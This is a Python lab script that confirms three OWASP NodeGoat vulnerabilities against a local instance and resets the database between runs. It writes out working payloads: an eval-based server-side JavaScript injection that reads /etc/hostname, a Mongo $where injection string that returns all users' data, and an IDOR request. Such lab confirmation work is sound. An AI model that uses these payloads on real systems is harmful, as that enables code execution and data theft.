#!/usr/bin/env python3
"""
nodegoat_confirm.py -- confirm OWASP NodeGoat vulns under sinkconfirm's evidence contract, with
vlab's golden-snapshot reset between candidates. vlab target #5.

NodeGoat is the OWASP "Top 10 for Node.js" teaching app (Node/Express + MongoDB). It is the lab's
SECOND NoSQL/Mongo target, and it reuses the MongoDB lifecycle + `mongorestore --drop` reset shim
built for Pixi in round 22 (its own mongod on 127.0.0.1:27018, independent of Pixi's 27017).

Surface vs Pixi: NodeGoat is a session-cookie web app with CSRF (`csurf`) enabled, so every
state-changing request needs a `_csrf` token lifted from the form. The confirmer carries a cookie
jar and refreshes the token per request. Headline classes confirmed here:
  * SSJS injection -> RCE  (A1): `eval(req.body.preTax)` in the contributions route runs attacker
    JavaScript on the server. NEW confirmed class (JS eval RCE, distinct from DVGA's shell command
    injection). Proven with a dual oracle inside the route's numeric guard: an arithmetic expression
    eval() computes but parseInt() would not, plus a server-side `fs.readFileSync` length.
  * NoSQL injection     (A1-2): the `threshold` query param is concatenated into a Mongo `$where`
    JS string in allocations-dao; `0' || '1'=='1` makes the predicate always-true -> every user's
    allocations are returned (filter bypass / data exfiltration).
  * Broken access control / IDOR (A4): `GET /allocations/:userId` queries the path `userId`, not the
    session user, so an authenticated user reads any other user's allocations by changing the path.

Reset = `mongorestore --drop` of the golden clean `nodegoat` DB. NodeGoat holds one long-lived
client, but mongorestore operates on the same database the handle points at, so restored collections
are visible without an app restart (verified; the confirmer restarts node only if a health check
fails after restore).
"""
from __future__ import annotations
import http.cookiejar, os, re, subprocess, sys, time, urllib.parse, urllib.request, urllib.error

sys.path.insert(0, os.environ.get("SINKCONFIRM_PKG", os.path.join(os.path.dirname(__file__), "..", "sinkconfirm")))
from sinkconfirm.result import ConfirmResult, Evidence, EvidenceStrength  # noqa: E402

VLAB   = os.environ.get("VLAB_ROOT", "/home/claude/vlab/vlab")
NG     = os.path.join(VLAB, "environments", "nodegoat")
BIN    = os.environ.get("NODEGOAT_BIN", os.path.join(NG, "vendor", "mongo", "bin"))
SRC    = os.environ.get("NODEGOAT_SRC", os.path.join(NG, "vendor", "src"))
RT     = os.environ.get("NODEGOAT_RT", "/home/claude/vlab/runtime/nodegoat")
DBPATH = os.path.join(RT, "db")
GOLDEN = os.environ.get("NODEGOAT_GOLDEN", os.path.join(RT, "golden"))
MONGO_LOG = os.path.join(RT, "mongod.log")
NODE_LOG  = os.path.join(RT, "nodegoat.log")
OUTP   = os.environ.get("NODEGOAT_OUT", "/home/claude/vlab/runtime/nodegoat_results.jsonl")

MONGO_PORT = int(os.environ.get("NODEGOAT_MONGO_PORT", "27018"))
DBNAME     = "nodegoat"
MONGO_URI  = f"mongodb://127.0.0.1:{MONGO_PORT}/{DBNAME}"
APP_PORT   = int(os.environ.get("NODEGOAT_PORT", "4000"))
BASE       = f"http://127.0.0.1:{APP_PORT}"

# seeded users (artifacts/db-reset.js): admin _id=1, user1 _id=2, user2 _id=3
USER, PW, USER_ID = "user1", "User1_123", 2
OTHER_ID = 3  # user2


class Cand:
    def __init__(self, cid, label, at, kind="nodejs_vuln", readiness="high"):
        self.id = cid; self.sink_label = label; self.sink_at = at
        self.evidence_kind = kind; self.readiness = readiness


class Session:
    """Cookie jar + CSRF-aware client for the NodeGoat web app."""
    def __init__(self):
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.cj), urllib.request.ProxyHandler({}))

    def get(self, path, timeout=15):
        try:
            r = self.op.open(BASE + path, timeout=timeout)
            return r.status, r.read().decode(errors="replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode(errors="replace")
        except Exception:
            return 0, ""

    def post(self, path, data, timeout=15):
        body = urllib.parse.urlencode(data).encode()
        try:
            r = self.op.open(urllib.request.Request(BASE + path, data=body, method="POST"), timeout=timeout)
            return r.status, r.read().decode(errors="replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode(errors="replace")
        except Exception:
            return 0, ""

    @staticmethod
    def csrf(html):
        m = (re.search(r'name="_csrf"[^>]*value="([^"]+)"', html)
             or re.search(r'value="([^"]+)"[^>]*name="_csrf"', html))
        return m.group(1) if m else None

    def login(self, user=USER, pw=PW):
        _st, html = self.get("/login")
        tok = self.csrf(html)
        st, html = self.post("/login", {"userName": user, "password": pw, "_csrf": tok or ""})
        return st, html


def _authed_session():
    s = Session()
    s.login()
    return s


# ---- lifecycle ---------------------------------------------------------------
def _listeners(port):
    for cmd in (["lsof", f"-i:{port}", "-sTCP:LISTEN", "-t"], ["fuser", f"{port}/tcp"]):
        try:
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=5).stdout
            pids = re.findall(r"\d+", out)
            if pids:
                return pids
        except Exception:
            pass
    return []


def _mongo_up():
    return bool(_listeners(MONGO_PORT))


def _app_up():
    s = Session()
    st, _ = s.get("/login", timeout=5)
    return st != 0


def _start_mongod():
    os.makedirs(DBPATH, exist_ok=True)
    subprocess.run([os.path.join(BIN, "mongod"), "--dbpath", DBPATH, "--port", str(MONGO_PORT),
                    "--bind_ip", "127.0.0.1", "--wiredTigerCacheSizeGB", "0.25",
                    "--nounixsocket", "--logpath", MONGO_LOG, "--fork"],
                   check=True, capture_output=True, text=True, timeout=60)
    for _ in range(30):
        if _mongo_up():
            return
        time.sleep(1)


def _users_count():
    import tempfile
    with tempfile.TemporaryDirectory() as td:
        subprocess.run([os.path.join(BIN, "mongodump"), "--host", "127.0.0.1", "--port", str(MONGO_PORT),
                        "--db", DBNAME, "-o", td], capture_output=True, timeout=60)
        f = os.path.join(td, DBNAME, "users.bson")
        if not os.path.exists(f):
            return 0
        data = open(f, "rb").read()
        n, i = 0, 0
        while i + 4 <= len(data):
            ln = int.from_bytes(data[i:i + 4], "little")
            if ln <= 0 or i + ln > len(data):
                break
            n += 1; i += ln
        return n


def _seed_db():
    env = dict(os.environ, MONGODB_URI=MONGO_URI, NODE_ENV="test")
    subprocess.run(["node", "artifacts/db-reset.js"], cwd=SRC, env=env,
                   check=True, capture_output=True, text=True, timeout=120)


def _capture_golden():
    os.makedirs(GOLDEN, exist_ok=True)
    subprocess.run([os.path.join(BIN, "mongodump"), "--host", "127.0.0.1", "--port", str(MONGO_PORT),
                    "--db", DBNAME, "-o", GOLDEN], check=True, capture_output=True, text=True, timeout=120)


def _start_node():
    env = dict(os.environ, MONGODB_URI=MONGO_URI, PORT=str(APP_PORT), NODE_ENV="production")
    subprocess.Popen(["node", "server.js"], cwd=SRC, env=env,
                     stdout=open(NODE_LOG, "a"), stderr=subprocess.STDOUT, start_new_session=True)
    for _ in range(30):
        if _app_up():
            return
        time.sleep(1)


def _kill_node():
    for pid in _listeners(APP_PORT):
        try:
            os.kill(int(pid), 9)
        except Exception:
            pass


def _ensure_up():
    os.makedirs(RT, exist_ok=True)
    if not _mongo_up():
        _start_mongod()
    if _users_count() == 0:
        _seed_db()
    if not os.path.isdir(os.path.join(GOLDEN, DBNAME)):
        _capture_golden()
    if not _app_up():
        _start_node()


def reset(timeout=30):
    """Golden-snapshot restore of the nodegoat DB. The app holds one long-lived client, but
    mongorestore --drop operates on the same database it points at, so restored collections are
    visible without a restart. Health-checked; node is restarted only if the check fails."""
    t0 = time.time()
    _ensure_up()
    r = subprocess.run([os.path.join(BIN, "mongorestore"), "--host", "127.0.0.1", "--port", str(MONGO_PORT),
                        "--drop", "--nsInclude", f"{DBNAME}.*", GOLDEN],
                       capture_output=True, text=True, timeout=timeout)
    ok = r.returncode == 0 and "restored successfully" in (r.stderr + r.stdout)
    # health: login must succeed against restored data
    s = Session()
    st, html = s.login()
    healthy = st == 200 and ("logout" in html.lower() or "profile" in html.lower() or "dashboard" in html.lower())
    if not healthy:
        _kill_node(); time.sleep(1); _start_node()
        s = Session(); st, html = s.login()
        healthy = st == 200
    return {"ok": bool(ok and healthy), "elapsed_s": round(time.time() - t0, 1)}


# ---- confirmations -----------------------------------------------------------
def _alloc_rows(html):
    """Pull the (stocks,funds,bonds) percentage triples rendered on an allocations page."""
    return re.findall(r"(\d+)\s*%", html)


def c_ssjs_injection_rce():
    """A1 SSJS injection: contributions route does eval(req.body.preTax). We inject (a) an arithmetic
    expression eval() computes but parseInt() would not, and (b) a server-side fs.readFileSync length
    -- both land inside the route's numeric/<=30 guard, and both read back on the contributions page,
    proving arbitrary server-side JavaScript execution."""
    cand = Cand("NODEGOAT_ssjs_eval_rce",
                "eval(req.body.preTax) / eval(req.body.afterTax) in contributions route",
                "app/routes/contributions.js:32", kind="server_side_js_injection")
    s = _authed_session()
    # independent ground truth for the fs oracle
    try:
        host_len = len(open("/etc/hostname").read().strip())
    except Exception:
        host_len = None
    if host_len is None or host_len > 16:
        return ConfirmResult.inconclusive(
            cand, blocker="could not read /etc/hostname locally to build the fs oracle within the route's <=30 "
            "numeric guard. NOT proven safe.", strength=EvidenceStrength.STRONG_STATIC,
            strategy="nodegoat/ssji/eval_rce")
    _st, html = s.get("/contributions")
    tok = Session.csrf(html)
    # Single-cell, order-independent oracle in preTax:
    #   fs.readFileSync('/etc/hostname').length + 2*7
    # eval() computes (host_len + 14); parseInt() of this string would be NaN. Reading preTax back as
    # exactly host_len+14 proves BOTH that an expression was evaluated AND that require()+fs ran server-side.
    pre_expr = "require('fs').readFileSync('/etc/hostname').toString().trim().length + 2*7"
    expected = host_len + 14
    s.post("/contributions", {"preTax": pre_expr, "afterTax": "0", "roth": "0", "_csrf": tok or ""})
    _st, back = s.get("/contributions")
    nums = _alloc_rows(back)                 # view cell order: preTax, roth, afterTax
    pre_val = int(nums[0]) if nums else None
    if pre_val == expected:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "ssjs_injection_rce", "endpoint": "POST /contributions (auth session)",
                 "body": {"preTax": pre_expr, "afterTax": "0", "roth": "0"},
                 "observed": {"preTax_readback": pre_val, "expected_host_len_plus_14": expected,
                              "server_hostname_len": host_len,
                              "note": "parseInt() of this string is NaN; only eval() yields a number"},
                 "non_destructive": "evaluates an arithmetic expression and reads a file's LENGTH only; "
                                    "no shell, no writes; reset restores contributions"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "server_side_js_execution",
                      f"contributions eval(req.body.preTax) ran "
                      f"require('fs').readFileSync('/etc/hostname').length + 2*7 and stored {pre_val}, exactly "
                      f"matching the server's own value ({host_len}+14={expected}). A safe parseInt would give "
                      "NaN; only eval executed the expression and the require()+fs read. SSJS injection / RCE.", {})],
            strategy="nodegoat/ssji/eval_rce",
            notes="eval() on unvalidated request body in contributions route -> server-side code execution.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"SSJS oracle not observed: preTax read back {pre_val}, expected {expected} "
        f"(host_len {host_len} + 14). NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="nodegoat/ssji/eval_rce")


def c_nosql_injection_allocations():
    """A1-2 NoSQL injection: allocations-dao builds {$where: `this.userId == N && this.stocks > '<threshold>'`}
    by string concatenation. threshold=`0' || '1'=='1` makes the predicate always-true -> every user's
    allocations are returned instead of just the session user's."""
    cand = Cand("NODEGOAT_nosql_where_allocations",
                "allocations-dao $where string built from unsanitized `threshold`",
                "app/data/allocations-dao.js:78 (GET /allocations/:userId?threshold=)",
                kind="nosql_injection")
    s = _authed_session()
    _st, baseline = s.get(f"/allocations/{USER_ID}")
    base_rows = _alloc_rows(baseline)
    inj = urllib.parse.quote("0' || '1'=='1")
    st, injected = s.get(f"/allocations/{USER_ID}?threshold={inj}")
    inj_rows = _alloc_rows(injected)
    # injection returns MORE rows (all users) than the single-user baseline
    if st == 200 and len(inj_rows) > len(base_rows) and len(inj_rows) >= 6:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "nosql_where_injection", "endpoint": "GET /allocations/:userId?threshold=",
                 "payload_threshold": "0' || '1'=='1",
                 "observed": {"http_status": st, "baseline_triples": len(base_rows) // 3,
                              "injected_triples": len(inj_rows) // 3,
                              "baseline_sample": base_rows[:3], "injected_sample": inj_rows[:6]},
                 "non_destructive": "a single GET with an always-true $where; reads rows, writes nothing"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "where_filter_bypass",
                      f"threshold=\"0' || '1'=='1\" concatenated into the $where JS predicate made it always-true: "
                      f"the query returned {len(inj_rows)//3} allocation rows (all users) vs {len(base_rows)//3} "
                      "for the session user alone. NoSQL injection -> filter bypass / cross-user data exfiltration.",
                      {"status": st})],
            strategy="nodegoat/nosqli/allocations_where",
            notes="Unsanitized threshold in a Mongo $where string -> NoSQL injection.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"threshold injection did not clearly widen the result set (base={len(base_rows)//3}, "
        f"inj={len(inj_rows)//3}, HTTP {st}). NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="nodegoat/nosqli/allocations_where")


def c_idor_allocations():
    """A4 broken access control / IDOR: GET /allocations/:userId queries the PATH userId, not the
    session user, so an authenticated user reads any other user's allocations by changing the path."""
    cand = Cand("NODEGOAT_idor_allocations",
                "GET /allocations/:userId uses req.params.userId, not req.session.userId",
                "app/routes/allocations.js:17 + allocations-dao.getByUserIdAndThreshold",
                kind="access_control")
    s = _authed_session()
    _st, mine = s.get(f"/allocations/{USER_ID}")       # user1's own
    st, other = s.get(f"/allocations/{OTHER_ID}")      # user2's, by changing the path
    mine_rows, other_rows = _alloc_rows(mine), _alloc_rows(other)
    # IDOR proven if the other-user page loads distinct allocation data for a userId that is not ours
    if st == 200 and other_rows and other_rows[:3] != mine_rows[:3] and f"/allocations/{OTHER_ID}" in other:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "idor_horizontal", "endpoint": f"GET /allocations/{OTHER_ID}",
                 "auth": f"session user _id={USER_ID} (user1)",
                 "observed": {"http_status": st, "own_triple": mine_rows[:3],
                              "other_user_triple": other_rows[:3], "other_user_id": OTHER_ID},
                 "non_destructive": "reads another user's allocations page; writes nothing"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "cross_user_object_read",
                      f"authenticated as user _id={USER_ID}, requesting /allocations/{OTHER_ID} returned user "
                      f"{OTHER_ID}'s allocation data ({other_rows[:3]}), distinct from our own ({mine_rows[:3]}). "
                      "The route trusts the path userId over the session -> horizontal IDOR.", {"status": st})],
            strategy="nodegoat/idor/allocations",
            notes="Path userId used instead of session userId -> broken access control (IDOR).")
    return ConfirmResult.inconclusive(
        cand, blocker=f"could not observe a distinct other-user allocations page (HTTP {st}, "
        f"own={mine_rows[:3]}, other={other_rows[:3]}). NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="nodegoat/idor/allocations")


CANDIDATES = [c_ssjs_injection_rce, c_nosql_injection_allocations, c_idor_allocations]


def main():
    print(f"NOTE: NodeGoat target {BASE}; MongoDB {MONGO_URI}; reset = vlab golden-snapshot "
          "(mongorestore --drop), no systemd/containers", file=sys.stderr)
    _ensure_up()
    out = []
    for fn in CANDIDATES:
        info = reset()
        r = fn()
        r.provenance = {"target": "nodegoat", "reset": info,
                        "reset_model": "vlab golden-snapshot (mongorestore --drop of clean nodegoat DB)",
                        "stack": "Node/Express + MongoDB (session cookie + CSRF)"}
        r.validate()
        out.append(r)
        print(f"  [reset ok={info['ok']} {info['elapsed_s']}s] [{r.verdict.value:12}] "
              f"{r.headline_strength.value:13} {r.candidate_id:34} <- {r.strategy}", file=sys.stderr)
    os.makedirs(os.path.dirname(OUTP), exist_ok=True)
    with open(OUTP, "w") as fh:
        for r in out:
            fh.write(__import__("json").dumps(r.to_dict()) + "\n")
    import collections, json
    print("\n=== NODEGOAT SUMMARY ===", dict(collections.Counter(r.verdict.value for r in out)), file=sys.stderr)
    print(f"wrote {OUTP}", file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
